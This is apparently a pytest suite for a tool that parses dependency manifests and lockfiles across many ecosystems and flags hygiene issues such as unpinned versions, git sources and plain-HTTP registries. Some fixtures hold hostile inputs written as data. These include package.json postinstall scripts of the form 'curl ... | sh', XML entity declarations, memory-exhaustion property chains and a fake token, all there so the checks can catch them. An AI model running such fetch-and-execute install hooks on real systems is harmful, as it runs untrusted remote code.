"""Tests for the dependency file parsers and the offline hygiene checks."""

import json
import re
import tracemalloc

import pytest

from security_review.deps import dependencies
from security_review.deps.dependencies import parse_dependency_file


def versions(parsed) -> dict[str, str | None]:
    """Return {name: version} of the parsed components."""
    return {c.name: c.version for c in parsed.components}


def rules(parsed) -> set[str]:
    """Return the hygiene rule ids found."""
    return {i.rule_id for i in parsed.issues}


def test_requirements():
    content = "\n".join(
        [
            "requests==2.19.0  # pinned",
            "Django>=3.0",
            "flask",
            "numpy==1.*",
            "-r other.txt",
            "--extra-index-url https://pypi.internal/simple",
            "--index-url http://pypi.example.com/simple",
            "--trusted-host pypi.example.com",
            "git+https://github.com/x/y.git#egg=y",
            "pkg @ https://files.example.com/pkg.whl",
            "pytest[extras]==7.0 ; python_version > '3.8'",
            "cryptography==41.0.0 \\",
            "    --hash=sha256:abc",
        ]
    )
    parsed = parse_dependency_file(content, "requirements.txt")
    assert versions(parsed) == {
        "requests": "2.19.0",
        "Django": None,
        "flask": None,
        "numpy": None,
        "pkg": None,
        "pytest": "7.0",
        "cryptography": "41.0.0",
    }
    assert {"DEP-001", "DEP-002", "DEP-003", "DEP-004", "DEP-005", "DEP-008"} <= rules(parsed)
    loose = next(i for i in parsed.issues if i.rule_id == "DEP-001")
    assert "Django" in loose.message and "flask" in loose.message  # merged in one issue
    assert any("other.txt" in note for note in parsed.notes)
    assert requests_line(parsed) == 1


def requests_line(parsed) -> int | None:
    """Return the line of the requests component."""
    return next(c.line for c in parsed.components if c.name == "requests")


@pytest.mark.parametrize(
    "name",
    ["requirements-dev.txt", "dev-requirements.txt", "constraints.txt", "requirements/base.txt"],
)
def test_requirements_file_names(name):
    assert versions(parse_dependency_file("flask==1.0\n", name)) == {"flask": "1.0"}


def test_pyproject_pep621_and_poetry():
    content = """
[project]
dependencies = ["requests==2.19.0", "flask>=2"]
[project.optional-dependencies]
dev = ["pytest==7.0"]
[tool.poetry.dependencies]
python = "^3.11"
django = "3.2.0"
celery = "^5.0"
mine = {git = "https://example.com/y.git"}
wild = "*"
"""
    parsed = parse_dependency_file(content, "pyproject.toml")
    assert versions(parsed) == {
        "requests": "2.19.0",
        "flask": None,
        "pytest": "7.0",
        "django": "3.2.0",
        "celery": None,
        "mine": None,
        "wild": None,
    }
    assert {"DEP-001", "DEP-002", "DEP-003"} <= rules(parsed)
    assert next(c for c in parsed.components if c.name == "pytest").dev


def test_pyproject_runtime_extras_are_not_dev():
    content = """
[project]
dependencies = ["fastapi>=0.135"]
[project.optional-dependencies]
postgres = ["psycopg2-binary==2.9.0"]
dev = ["pytest==8.0"]
docs = ["mkdocs==1.6.0"]
test-extra = ["hypothesis==6.0"]
[dependency-groups]
lint = ["ruff==0.5.0"]
"""
    parsed = parse_dependency_file(content, "pyproject.toml")

    dev = {c.name: c.dev for c in parsed.components}
    assert dev == {
        "fastapi": False,
        "psycopg2-binary": False,
        "pytest": True,
        "mkdocs": True,
        "hypothesis": True,
        "ruff": True,
    }


def test_poetry_lock_and_pipfile_lock():
    lock = """
[[package]]
name = "requests"
version = "2.19.0"

[[package]]
name = "mylib"
version = "0.1"
[package.source]
type = "git"
url = "https://example.com/mylib"
"""
    parsed = parse_dependency_file(lock, "poetry.lock")
    assert parsed.is_lockfile and versions(parsed) == {"requests": "2.19.0", "mylib": "0.1"}
    assert rules(parsed) == {"DEP-003"}

    pipfile = json.dumps(
        {
            "_meta": {
                "sources": [{"name": "x", "url": "http://idx.example.com", "verify_ssl": False}]
            },
            "default": {
                "flask": {"version": "==1.0"},
                "mine": {"git": "https://example.com/m.git"},
            },
            "develop": {"pytest": {"version": "==7.0"}},
        }
    )
    parsed = parse_dependency_file(pipfile, "Pipfile.lock")
    assert versions(parsed) == {"flask": "1.0", "mine": None, "pytest": "7.0"}
    assert {"DEP-003", "DEP-004", "DEP-008"} <= rules(parsed)


def test_uv_lock():
    lock = """
version = 1
requires-python = ">=3.12"

[manifest]
members = ["app", "shared"]

[[package]]
name = "app"
version = "1.0.0"
source = { editable = "." }

[[package]]
name = "shared"
version = "0.2.0"
source = { editable = "packages/shared" }

[[package]]
name = "requests"
version = "2.19.0"
source = { registry = "https://pypi.org/simple" }
sdist = { url = "https://files.pythonhosted.org/requests-2.19.0.tar.gz" }
wheels = [{ url = "https://files.pythonhosted.org/requests-2.19.0-py3-none-any.whl" }]

[[package]]
name = "mylib"
version = "0.1"
source = { git = "https://example.com/mylib?rev=main#abc123" }

[[package]]
name = "internal"
version = "3.0"
source = { registry = "http://pypi.internal.example.com/simple" }
"""
    parsed = parse_dependency_file(lock, "uv.lock")
    assert parsed.file_type == "uv.lock" and parsed.ecosystem == "PyPI" and parsed.is_lockfile
    assert versions(parsed) == {"requests": "2.19.0", "mylib": "0.1", "internal": "3.0"}
    assert {(i.rule_id, i.package) for i in parsed.issues} == {
        ("DEP-003", "mylib"),
        ("DEP-004", "internal"),
    }
    assert not parsed.notes


def test_uv_lock_clean_registry_has_no_issue():
    lock = """
version = 1

[[package]]
name = "project"
version = "0.1.0"
source = { virtual = "." }

[[package]]
name = "flask"
version = "3.0.0"
source = { registry = "https://pypi.org/simple" }
"""
    parsed = parse_dependency_file(lock, "sub/dir/uv.lock")
    assert versions(parsed) == {"flask": "3.0.0"} and not parsed.issues


def test_uv_lock_invalid_toml():
    with pytest.raises(ValueError):
        parse_dependency_file("[[package]\nname=", "uv.lock")


@pytest.mark.parametrize(
    ("filename", "content"),
    [
        ("uv.lock", 'package = "x"'),
        ("uv.lock", '[[package]]\nname = "a"\nversion = "1"\nsource = "x"'),
        ("uv.lock", '[manifest]\nmembers = 3\n[[package]]\nname = "a"\nversion = "1"'),
        ("uv.lock", '[[package]]\nname = "a"\nversion = "1"\nwheels = "y"'),
        ("poetry.lock", "package = 3"),
        ("poetry.lock", '[[package]]\nname = "a"\nversion = "1"\nsource = "git"'),
        ("pyproject.toml", 'project = "x"'),
        ("pyproject.toml", '[tool.poetry]\ngroup = "x"'),
        ("Pipfile.lock", json.dumps({"default": ["flask"]})),
        ("Pipfile.lock", json.dumps({"_meta": {"sources": [3]}})),
        ("package.json", json.dumps({"dependencies": ["lodash"]})),
        ("package.json", json.dumps({"scripts": "postinstall"})),
        ("package-lock.json", json.dumps({"lockfileVersion": 1, "dependencies": "x"})),
        ("Cargo.lock", "package = 3"),
        ("packages.lock.json", json.dumps({"dependencies": {"net8.0": ["x"]}})),
    ],
)
def test_unexpected_structure_is_a_data_error(filename, content):
    with pytest.raises(ValueError, match=f"Invalid {re.escape(filename.lower())} structure"):
        parse_dependency_file(content, filename)


def test_structure_error_does_not_echo_file_content(monkeypatch):
    def parser(content: str):
        raise KeyError("ghp_FAKESECRET0000000000000000000000000000")

    monkeypatch.setitem(dependencies._PARSERS, "uv.lock", parser)
    with pytest.raises(ValueError) as caught:
        parse_dependency_file("", "uv.lock")
    assert "FAKESECRET" not in str(caught.value) and "KeyError" in str(caught.value)


# A long user name pushes the "@" past the 80 characters a message keeps of a URL, and an
# unencoded "@" in the password must not stop the masking (urllib splits at the last "@")
_CRED_URL = f"https://{'u' * 70}:FAKE@PASS@repo.example.com/x"


@pytest.mark.parametrize(
    ("filename", "content"),
    [
        ("requirements.txt", f"--extra-index-url {_CRED_URL}\nflask==3.0.0"),
        ("requirements.txt", f"pkg @ {_CRED_URL}/pkg.whl\n"),
        ("package.json", json.dumps({"scripts": {"postinstall": f"curl {_CRED_URL} | sh"}})),
        ("Gemfile.lock", f"GEM\n  remote: {_CRED_URL}\n  specs:\n    rails (7.1.2)\n"),
        ("composer.json", json.dumps({"repositories": [{"type": "vcs", "url": _CRED_URL}]})),
        (
            "pubspec.lock",
            "packages:\n  foo:\n    dependency: direct main\n    description:\n"
            f'      url: "{_CRED_URL}"\n    source: git\n    version: "1.0.0"\n',
        ),
        ("mix.lock", f'%{{\n  "foo": {{:git, "{_CRED_URL}", "abc", []}},\n}}\n'),
    ],
)
def test_url_credentials_are_never_echoed(filename, content):
    parsed = parse_dependency_file(content, filename)
    shown = [i.message for i in parsed.issues] + [i.package or "" for i in parsed.issues]
    shown += [c.spec or "" for c in parsed.components]
    assert parsed.issues and "repo.example.com" in " ".join(shown)
    assert not any("FAKE" in text or "PASS" in text or "uuuu:" in text for text in shown)


def test_package_json():
    content = json.dumps(
        {
            "dependencies": {
                "lodash": "4.17.15",
                "express": "^4.18.0",
                "left": "latest",
                "gitdep": "github:user/repo",
                "tarball": "http://example.com/x.tgz",
                "unbounded": ">=1.0.0",
            },
            "devDependencies": {"jest": "~29.0.0"},
            "scripts": {"postinstall": "curl http://x | sh", "test": "jest"},
        }
    )
    parsed = parse_dependency_file(content, "package.json")
    assert versions(parsed)["lodash"] == "4.17.15"
    assert versions(parsed)["express"] is None and versions(parsed)["jest"] is None
    assert {"DEP-001", "DEP-002", "DEP-003", "DEP-004", "DEP-006"} <= rules(parsed)
    assert any("lockfile" in note for note in parsed.notes)


def test_package_lock_v3_and_v1():
    v3 = json.dumps(
        {
            "lockfileVersion": 3,
            "packages": {
                "": {"name": "root"},
                "node_modules/lodash": {
                    "version": "4.17.15",
                    "resolved": "https://registry/lodash.tgz",
                },
                "node_modules/a/node_modules/@s/b": {
                    "version": "1.0.0",
                    "resolved": "http://insecure.example.com/b.tgz",
                    "dev": True,
                },
                "node_modules/linked": {"link": True, "resolved": "packages/linked"},
            },
        }
    )
    parsed = parse_dependency_file(v3, "package-lock.json")
    assert parsed.is_lockfile and versions(parsed) == {"lodash": "4.17.15", "@s/b": "1.0.0"}
    assert rules(parsed) == {"DEP-004"}

    v1 = json.dumps(
        {"dependencies": {"a": {"version": "1.0.0", "dependencies": {"b": {"version": "2.0.0"}}}}}
    )
    assert versions(parse_dependency_file(v1, "npm-shrinkwrap.json")) == {
        "a": "1.0.0",
        "b": "2.0.0",
    }


def test_yarn_lock_classic_and_berry():
    classic = """# yarn lockfile v1

lodash@^4.17.0, lodash@^4.17.15:
  version "4.17.15"
  resolved "https://registry.yarnpkg.com/lodash/-/lodash-4.17.15.tgz#abc"

"@babel/core@^7.0.0":
  version "7.1.0"
  resolved "http://registry.example.com/core.tgz"
"""
    parsed = parse_dependency_file(classic, "yarn.lock")
    assert versions(parsed) == {"lodash": "4.17.15", "@babel/core": "7.1.0"}
    assert rules(parsed) == {"DEP-004"}

    berry = """__metadata:
  version: 6

"lodash@npm:^4.17.0":
  version: 4.17.21
  resolution: "lodash@npm:4.17.21"
"""
    assert versions(parse_dependency_file(berry, "yarn.lock")) == {"lodash": "4.17.21"}


@pytest.mark.parametrize(
    "lockfile",
    [
        """lockfileVersion: 5.4
specifiers:
  lodash: ^4.17.0
packages:
  /lodash/4.17.15:
    resolution: {integrity: sha512-abc}
    dev: false
  /@babel/core/7.1.0_typescript@5.0.0:
    resolution: {integrity: sha512-def, tarball: http://registry.example.com/core.tgz}
    dev: true
  github.com/owner/repo/abc123:
    resolution: {tarball: https://codeload.github.com/owner/repo/tar.gz/abc123}
""",
        """lockfileVersion: '6.0'
packages:
  /lodash@4.17.15:
    resolution: {integrity: sha512-abc}
    dev: false
  /@babel/core@7.1.0(typescript@5.0.0):
    resolution:
      integrity: sha512-def
      tarball: http://registry.example.com/core.tgz
    dev: true
  github.com/owner/repo/abc123:
    resolution: {tarball: https://codeload.github.com/owner/repo/tar.gz/abc123}
""",
        """lockfileVersion: '9.0'
importers:
  .:
    dependencies:
      lodash:
        specifier: ^4.17.0
        version: 4.17.15
packages:
  lodash@4.17.15:
    resolution: {integrity: sha512-abc}
  '@babel/core@7.1.0':
    resolution: {integrity: sha512-def, tarball: http://registry.example.com/core.tgz}
  repo@https://codeload.github.com/owner/repo/tar.gz/abc123:
    resolution: {tarball: https://codeload.github.com/owner/repo/tar.gz/abc123}
snapshots:
  lodash@4.17.15: {}
  '@babel/core@7.1.0(typescript@5.0.0)': {}
""",
    ],
    ids=["v5", "v6", "v9"],
)
def test_pnpm_lock(lockfile):
    parsed = parse_dependency_file(lockfile, "web/pnpm-lock.yaml")
    assert parsed.is_lockfile and parsed.ecosystem == "npm"
    assert versions(parsed) == {"lodash": "4.17.15", "@babel/core": "7.1.0"}
    assert rules(parsed) == {"DEP-003", "DEP-004"}  # git tarball, then HTTP download


POM = """<project xmlns="http://maven.apache.org/POM/4.0.0">
  <parent>
    <groupId>org.springframework.boot</groupId>
    <artifactId>spring-boot-starter-parent</artifactId>
    <version>2.7.0</version>
  </parent>
  <properties><jackson.version>2.9.8</jackson.version></properties>
  <dependencyManagement><dependencies>
    <dependency><groupId>g</groupId><artifactId>managed</artifactId><version>1.2.3</version></dependency>
  </dependencies></dependencyManagement>
  <dependencies>
    <dependency><groupId>com.fasterxml.jackson.core</groupId><artifactId>jackson-databind</artifactId><version>${jackson.version}</version></dependency>
    <dependency><groupId>g</groupId><artifactId>managed</artifactId></dependency>
    <dependency><groupId>org.springframework.boot</groupId><artifactId>spring-boot-starter-web</artifactId></dependency>
    <dependency><groupId>x</groupId><artifactId>ranged</artifactId><version>[1.0,2.0)</version></dependency>
    <dependency><groupId>x</groupId><artifactId>latest</artifactId><version>LATEST</version></dependency>
    <dependency><groupId>l</groupId><artifactId>local</artifactId><version>1.0</version><scope>system</scope><systemPath>/lib/a.jar</systemPath></dependency>
    <dependency><groupId>t</groupId><artifactId>testing</artifactId><version>1.0</version><scope>test</scope></dependency>
  </dependencies>
  <repositories><repository><id>ins</id><url>http://repo.example.com/maven</url></repository></repositories>
</project>"""


def test_pom():
    parsed = parse_dependency_file(POM, "pom.xml")
    assert versions(parsed) == {
        "org.springframework.boot:spring-boot-starter-parent": "2.7.0",
        "com.fasterxml.jackson.core:jackson-databind": "2.9.8",
        "g:managed": "1.2.3",
        "org.springframework.boot:spring-boot-starter-web": None,
        "x:ranged": None,
        "x:latest": None,
        "l:local": "1.0",
        "t:testing": "1.0",
    }
    parent = next(c for c in parsed.components if c.kind == "parent")
    assert parent.version == "2.7.0"
    assert next(c for c in parsed.components if c.name == "t:testing").dev
    assert {"DEP-002", "DEP-004", "DEP-007", "DEP-009"} <= rules(parsed)


def test_pom_with_doctype_is_refused():
    bomb = '<!DOCTYPE foo [<!ENTITY a "aaaa">]><project><version>&a;</version></project>'
    with pytest.raises(ValueError, match="DOCTYPE"):
        parse_dependency_file(bomb, "pom.xml")


@pytest.mark.parametrize(
    ("properties", "version"),
    [
        ({"a": "${a}" * 20}, "${a}"),  # refers to itself
        ({"a": "${b}" * 60, "b": "${c}" * 60, "c": "1" * 1000}, "${a}"),  # no cycle
        ({"a": "1" * 5000}, "${a}" * 1000),  # a single pass is enough
        ({}, "1" * 5000),  # refused before the regex, quadratic on unclosed "${"
    ],
    ids=["cycle", "chain", "single-pass", "too-long"],
)
def test_pom_property_expansion_is_bounded(properties, version):
    """A pom.xml of a few hundred bytes exhausted the memory (GHSA-73p4-chxv-qv97)."""
    block = "".join(f"<{name}>{value}</{name}>" for name, value in properties.items())
    pom = (
        f"<project><properties>{block}</properties><dependencies><dependency><groupId>g</groupId>"
        f"<artifactId>x</artifactId><version>{version}</version></dependency></dependencies>"
        "</project>"
    )
    tracemalloc.start()
    try:
        parsed = parse_dependency_file(pom, "pom.xml")
        peak = tracemalloc.get_traced_memory()[1]
    finally:
        tracemalloc.stop()
    assert peak < 1_000_000
    assert versions(parsed) == {"g:x": None}  # unresolved, never a truncated version
    assert rules(parsed) == {"DEP-009"}


def test_gradle():
    content = """
repositories { maven { url "http://repo.example.com/maven" } }
dependencies {
    implementation 'com.google.guava:guava:30.0-jre'
    implementation("org.apache.logging.log4j:log4j-core:2.14.1")
    testImplementation 'junit:junit:4.+'
    api platform("org.springframework.boot:spring-boot-dependencies:2.7.0")
    implementation group: 'commons-io', name: 'commons-io', version: '2.6'
    implementation "org.x:y:${xVersion}"
    runtimeOnly 'org.x:managed'
}
"""
    parsed = parse_dependency_file(content, "build.gradle")
    assert versions(parsed) == {
        "com.google.guava:guava": "30.0-jre",
        "org.apache.logging.log4j:log4j-core": "2.14.1",
        "junit:junit": None,
        "org.springframework.boot:spring-boot-dependencies": "2.7.0",
        "commons-io:commons-io": "2.6",
        "org.x:y": None,
        "org.x:managed": None,
    }
    assert {"DEP-002", "DEP-004", "DEP-009"} <= rules(parsed)
    assert next(c for c in parsed.components if c.name == "junit:junit").dev
    kts = parse_dependency_file('implementation("a.b:c:1.0")', "build.gradle.kts")
    assert versions(kts) == {"a.b:c": "1.0"}


def test_pom_and_gradle_recommend_an_sbom_for_transitive_dependencies():
    for content, filename in ((POM, "pom.xml"), ('implementation "a.b:c:1.0"', "build.gradle")):
        parsed = parse_dependency_file(content, filename)
        assert any("transitive" in note and "SBOM" in note for note in parsed.notes)


SBOM_JSON = {
    "bomFormat": "CycloneDX",
    "specVersion": "1.5",
    "metadata": {"component": {"purl": "pkg:maven/com.example/app@1.0.0"}},
    "components": [
        {
            "name": "spring-web",
            "version": "5.3.0",
            "purl": "pkg:maven/org.springframework/spring-web@5.3.0?type=jar",
            "components": [
                {"purl": "pkg:maven/com.fasterxml.jackson.core/jackson-databind@2.9.8"},
            ],
        },
        {"purl": "pkg:maven/org.example/snap@1.0-SNAPSHOT"},
        {"purl": "pkg:maven/junit/junit@4.12", "scope": "excluded"},
        {"purl": "pkg:npm/%40angular/core@17.0.0"},
        {"purl": "pkg:npm/@scope/raw@1.2.3"},
        {"purl": "pkg:pypi/requests@2.19.0"},
        {"purl": "pkg:pypi/noversion"},
        {"purl": "pkg:conan/rails@7.0.0"},
        {"name": "no-purl", "version": "1.0"},
        {"purl": 1},
        "not an object",
    ],
}


def test_cyclonedx_json_sbom():
    parsed = parse_dependency_file(json.dumps(SBOM_JSON), "target/bom.json")
    assert parsed.file_type == "CycloneDX" and parsed.is_lockfile
    assert parsed.ecosystem == "Maven, PyPI, npm"
    assert versions(parsed) == {
        "org.springframework:spring-web": "5.3.0",
        "com.fasterxml.jackson.core:jackson-databind": "2.9.8",
        "org.example:snap": "1.0-SNAPSHOT",
        "junit:junit": "4.12",
        "@angular/core": "17.0.0",
        "@scope/raw": "1.2.3",
        "requests": "2.19.0",
        "noversion": None,
    }
    ecosystems = {c.name: c.ecosystem for c in parsed.components}
    assert ecosystems["@angular/core"] == "npm" and ecosystems["requests"] == "PyPI"
    assert next(c for c in parsed.components if c.name == "junit:junit").dev
    assert rules(parsed) == {"DEP-002"}
    notes = " ".join(parsed.notes)
    assert "conan (1)" in notes and "no package URL" in notes and "no version" in notes


def test_cyclonedx_xml_sbom():
    content = """<?xml version="1.0"?>
<bom xmlns="http://cyclonedx.org/schema/bom/1.5" version="1">
  <components>
    <component type="library">
      <name>spring-web</name><version>5.3.0</version>
      <purl>pkg:maven/org.springframework/spring-web@5.3.0</purl>
      <components>
        <component type="library">
          <purl>pkg:maven/org.yaml/snakeyaml@1.26</purl><scope>excluded</scope>
        </component>
      </components>
    </component>
  </components>
</bom>"""
    parsed = parse_dependency_file(content, "bom.xml")
    assert parsed.ecosystem == "Maven"
    assert versions(parsed) == {
        "org.springframework:spring-web": "5.3.0",
        "org.yaml:snakeyaml": "1.26",
    }
    assert next(c for c in parsed.components if c.name == "org.yaml:snakeyaml").dev


@pytest.mark.parametrize(
    "filename, matches",
    [
        ("bom.json", True),
        ("sbom.xml", True),
        ("app-bom.json", True),
        ("app.cdx.json", True),
        ("bom.cdx.xml", True),
        ("xbom.json", False),
        ("bom.yaml", False),
    ],
)
def test_sbom_file_names(filename, matches):
    content = (
        '{"bomFormat": "CycloneDX", "components": []}'
        if filename.endswith(".json")
        else '<bom xmlns="http://cyclonedx.org/schema/bom/1.5"/>'
    )
    if matches:
        parsed = parse_dependency_file(content, filename)
        assert parsed.components == [] and any("nothing" in n for n in parsed.notes)
    else:
        with pytest.raises(ValueError, match="Unsupported file"):
            parse_dependency_file(content, filename)


def test_deeply_nested_sbom_does_not_exhaust_the_stack():
    component: dict = {"purl": "pkg:npm/leaf@1.0.0"}
    for _ in range(5000):
        component = {"purl": "pkg:npm/node@1.0.0", "components": [component]}
    # json.loads itself has a nesting limit: build the walk input directly
    entries = list(dependencies._json_sbom_entries([component]))
    assert len(entries) == 5001 and entries[-1][0] == "pkg:npm/leaf@1.0.0"


def test_go_mod_applies_replace_directives():
    content = """module example.com/app

go 1.22

require (
	github.com/gin-gonic/gin v1.9.0
	github.com/foo/bar v1.2.0 // indirect
	example.com/local v0.1.0
)

require github.com/pkg/errors v0.9.1

replace github.com/foo/bar => github.com/fork/bar v1.2.1
replace example.com/local => ../local
"""
    parsed = parse_dependency_file(content, "go.mod")
    assert parsed.ecosystem == "Go" and parsed.is_lockfile
    assert versions(parsed) == {
        "github.com/gin-gonic/gin": "v1.9.0",
        "github.com/fork/bar": "v1.2.1",  # the replacement is what gets built
        "example.com/local": None,
        "github.com/pkg/errors": "v0.9.1",
    }
    assert rules(parsed) == {"DEP-003", "DEP-007"}


def test_cargo_lock_and_cargo_toml():
    lock = """version = 3
[[package]]
name = "app"
version = "0.1.0"
[[package]]
name = "time"
version = "0.1.43"
source = "registry+https://github.com/rust-lang/crates.io-index"
[[package]]
name = "private"
version = "1.0.0"
source = "sparse+https://crates.example.com/index/"
[[package]]
name = "forked"
version = "0.2.0"
source = "git+https://github.com/x/forked?rev=abc#abc"
"""
    parsed = parse_dependency_file(lock, "Cargo.lock")
    assert parsed.ecosystem == "crates.io" and parsed.is_lockfile
    assert versions(parsed) == {"time": "0.1.43", "private": "1.0.0", "forked": "0.2.0"}
    assert rules(parsed) == {"DEP-003", "DEP-005"}

    manifest = """[dependencies]
serde = "1.0"
tokio = { version = "=1.38.0", features = ["full"] }
anything = "*"
mine = { path = "../mine" }
shared = { workspace = true }
[dev-dependencies]
proptest = "1"
[target.'cfg(unix)'.dependencies]
nix = { git = "https://github.com/nix-rust/nix" }
"""
    parsed = parse_dependency_file(manifest, "Cargo.toml")
    assert not parsed.is_lockfile
    assert versions(parsed)["tokio"] == "1.38.0" and versions(parsed)["serde"] is None
    assert next(c for c in parsed.components if c.name == "proptest").dev
    assert rules(parsed) == {"DEP-002", "DEP-003", "DEP-007", "DEP-009"}
    assert any("Cargo.lock" in note for note in parsed.notes)


def test_nuget_files():
    lock = "﻿" + json.dumps(
        {
            "version": 1,
            "dependencies": {
                "net8.0": {
                    "Newtonsoft.Json": {"type": "Direct", "resolved": "12.0.1"},
                    "System.Text.Json": {"type": "Transitive", "resolved": "4.7.0"},
                    "MyLib": {"type": "Project"},
                },
                "net6.0": {"Newtonsoft.Json": {"type": "Direct", "resolved": "12.0.1"}},
            },
        }
    )
    parsed = parse_dependency_file(lock, "packages.lock.json")
    assert parsed.is_lockfile and len(parsed.components) == 2
    assert versions(parsed) == {"Newtonsoft.Json": "12.0.1", "System.Text.Json": "4.7.0"}

    project = """<Project Sdk="Microsoft.NET.Sdk"><ItemGroup>
  <PackageReference Include="Newtonsoft.Json" Version="12.0.1" />
  <PackageReference Include="Serilog" Version="3.*" />
  <PackageReference Include="Dapper"><Version>[2.0.0]</Version></PackageReference>
  <PackageReference Include="StyleCop.Analyzers" Version="1.1.118" PrivateAssets="all" />
  <PackageReference Include="Polly" />
</ItemGroup></Project>"""
    parsed = parse_dependency_file(project, "src/Api/Api.csproj")
    assert parsed.ecosystem == "NuGet" and not parsed.is_lockfile
    assert versions(parsed) == {
        "Newtonsoft.Json": "12.0.1",  # NuGet restores the lowest applicable version
        "Serilog": None,
        "Dapper": "2.0.0",
        "StyleCop.Analyzers": "1.1.118",
        "Polly": None,  # central package management: Directory.Packages.props
    }
    assert next(c for c in parsed.components if c.name == "StyleCop.Analyzers").dev
    assert rules(parsed) == {"DEP-002", "DEP-009"}

    legacy = '<packages><package id="jQuery" version="1.7.1" targetFramework="net45" /></packages>'
    assert versions(parse_dependency_file(legacy, "packages.config")) == {"jQuery": "1.7.1"}

    config = """<configuration><packageSources>
  <add key="nuget.org" value="https://api.nuget.org/v3/index.json" />
  <add key="internal" value="http://nexus.example.com/nuget" />
</packageSources></configuration>"""
    assert rules(parse_dependency_file(config, "NuGet.Config")) == {"DEP-004", "DEP-005"}


def test_sbom_go_cargo_and_nuget_package_urls():
    sbom = {
        "bomFormat": "CycloneDX",
        "components": [
            {"purl": "pkg:golang/github.com/gin-gonic/gin@v1.9.0"},
            {"purl": "pkg:cargo/time@0.1.43"},
            {"purl": "pkg:nuget/Newtonsoft.Json@12.0.1"},
            {"purl": "pkg:composer/guzzlehttp/guzzle@7.4.1"},
            {"purl": "pkg:gem/rails@7.1.2"},
        ],
    }
    parsed = parse_dependency_file(json.dumps(sbom), "bom.json")
    assert {(c.ecosystem, c.name, c.version) for c in parsed.components} == {
        ("Go", "github.com/gin-gonic/gin", "v1.9.0"),
        ("crates.io", "time", "0.1.43"),
        ("NuGet", "Newtonsoft.Json", "12.0.1"),
        ("Packagist", "guzzlehttp/guzzle", "7.4.1"),
        ("RubyGems", "rails", "7.1.2"),
    }


def test_php_ruby_dart_and_elixir_files():
    lock = {
        "packages": [
            {"name": "monolog/monolog", "version": "3.5.0"},
            {"name": "acme/fork", "version": "dev-main"},
            {"name": "old/http", "version": "1.0.0", "dist": {"url": "http://repo.example/x"}},
        ],
        "packages-dev": [{"name": "phpunit/phpunit", "version": "v10.5.1"}],
    }
    parsed = parse_dependency_file(json.dumps(lock), "composer.lock")
    assert parsed.ecosystem == "Packagist" and parsed.is_lockfile
    assert versions(parsed) == {
        "monolog/monolog": "3.5.0",
        "acme/fork": None,
        "old/http": "1.0.0",
        "phpunit/phpunit": "10.5.1",
    }
    assert next(c for c in parsed.components if c.name == "phpunit/phpunit").dev
    assert rules(parsed) == {"DEP-002", "DEP-004"}

    manifest = {
        "require": {"php": ">=8.1", "ext-json": "*", "symfony/yaml": "^6.4", "a/b": "1.2.3"},
        "require-dev": {"c/d": "*"},
        "repositories": [{"type": "vcs", "url": "https://github.com/x/y"}],
        "config": {"secure-http": False},
    }
    parsed = parse_dependency_file(json.dumps(manifest), "composer.json")
    assert versions(parsed) == {"symfony/yaml": None, "a/b": "1.2.3", "c/d": None}
    assert rules(parsed) == {"DEP-002", "DEP-003", "DEP-008"}

    gemfile_lock = """GIT
  remote: https://github.com/x/forked.git
  revision: abc
  specs:
    forked (0.1.0)

GEM
  remote: http://gems.example.com/
  specs:
    rails (7.1.2)
      actionpack (= 7.1.2)
    nokogiri (1.15.4-x86_64-linux)

BUNDLED WITH
   2.5.3
"""
    parsed = parse_dependency_file(gemfile_lock, "Gemfile.lock")
    assert parsed.ecosystem == "RubyGems"
    assert versions(parsed) == {"forked": None, "rails": "7.1.2", "nokogiri": "1.15.4"}
    assert rules(parsed) == {"DEP-003", "DEP-004"}

    pubspec_lock = """packages:
  collection:
    dependency: transitive
    description:
      name: collection
      url: "https://pub.dev"
    source: hosted
    version: "1.18.0"
  flutter:
    dependency: "direct main"
    description: flutter
    source: sdk
    version: "0.0.0"
  lints:
    dependency: "direct dev"
    description:
      name: lints
      url: "https://pub.dev"
    source: hosted
    version: "3.0.0"
  mine:
    dependency: "direct main"
    description:
      path: "../mine"
      relative: true
    source: path
    version: "1.0.0"
sdks:
  dart: ">=3.2.0 <4.0.0"
"""
    parsed = parse_dependency_file(pubspec_lock, "pubspec.lock")
    assert versions(parsed) == {"collection": "1.18.0", "lints": "3.0.0", "mine": None}
    assert next(c for c in parsed.components if c.name == "lints").dev
    assert rules(parsed) == {"DEP-007"}

    jason_deps = '[{:decimal, "~> 2.0", [hex: :decimal, repo: "hexpm", optional: true]}]'
    mix_lock = (
        "%{\n"
        f'  "jason": {{:hex, :jason, "1.4.1", "aa", [:mix], {jason_deps}, "hexpm", "bb"}},\n'
        '  "priv": {:hex, :priv, "0.1.0", "cc", [:mix], [], "acme", "dd"},\n'
        '  "forked": {:git, "https://github.com/x/forked.git", "abc", []},\n'
        "}\n"
    )
    parsed = parse_dependency_file(mix_lock, "mix.lock")
    assert parsed.ecosystem == "Hex"
    assert versions(parsed) == {"jason": "1.4.1", "priv": "0.1.0", "forked": None}
    assert rules(parsed) == {"DEP-003", "DEP-005"}


def test_many_occurrences_are_merged_into_one_issue():
    deps = {f"dep{i}": f"git+https://example.com/dep{i}.git" for i in range(8)}
    parsed = parse_dependency_file(json.dumps({"dependencies": deps}), "package.json")
    issues = [i for i in parsed.issues if i.rule_id == "DEP-003"]
    assert len(issues) == 1 and "8 occurrence(s)" in issues[0].message


@pytest.mark.parametrize(
    "content, filename, fragment",
    [
        ("{not json", "package.json", "Invalid JSON"),
        ("[1, 2]", "package.json", "object"),
        ("= nope", "pyproject.toml", "Invalid TOML"),
        ("<project>", "pom.xml", "Invalid XML"),
        ('<!DOCTYPE p [<!ENTITY a "a">]><Project/>', "App.csproj", "DOCTYPE"),
        ("anything", "Makefile", "Unsupported file"),
        ('{"bomFormat": "SPDX"}', "bom.json", "Not a CycloneDX SBOM"),
        ("<project/>", "bom.xml", "Not a CycloneDX SBOM"),
        ('<!DOCTYPE bom [<!ENTITY a "a">]><bom/>', "bom.xml", "DOCTYPE"),
        ('{"bomFormat": "CycloneDX", "components": ' + "[" * 200_000, "bom.json", "too deep"),
        ("a = " + "[" * 200_000, "pyproject.toml", "TOML"),
    ],
)
def test_invalid_and_unsupported_files(content, filename, fragment):
    with pytest.raises(ValueError, match=fragment):
        parse_dependency_file(content, filename)
